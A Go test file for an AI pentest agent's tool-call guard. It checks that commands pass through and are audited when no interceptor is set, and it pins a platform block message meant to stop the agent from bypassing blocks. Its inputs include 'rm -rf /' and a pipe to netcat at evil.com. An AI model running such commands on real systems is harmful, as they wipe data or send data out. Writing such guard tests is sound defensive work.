package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

// TestSystemBlockMessageFraming pins the platform-governance framing
// (systemBlockMessage). It is the model-facing tool_result that steers the pentest
// agent away from bypassing an intercept block, and for the ask-block paths the same
// string lands in the /api/audit record, so it must keep stating that the block comes
// from the platform (not the target) and that the operation is forbidden.
func TestSystemBlockMessageFraming(t *testing.T) {
	got := systemBlockMessage("<원인>")
	want := "【ARTEX 플랫폼 통제·대상 측 방어 아님】이 호출은 플랫폼이 차단했습니다. 원인: <원인>. 이 작업은 금지되어 있습니다."
	if got != want {
		t.Errorf("systemBlockMessage framing drifted:\n got %q\nwant %q", got, want)
	}
}

var _ = hook.PreToolUse
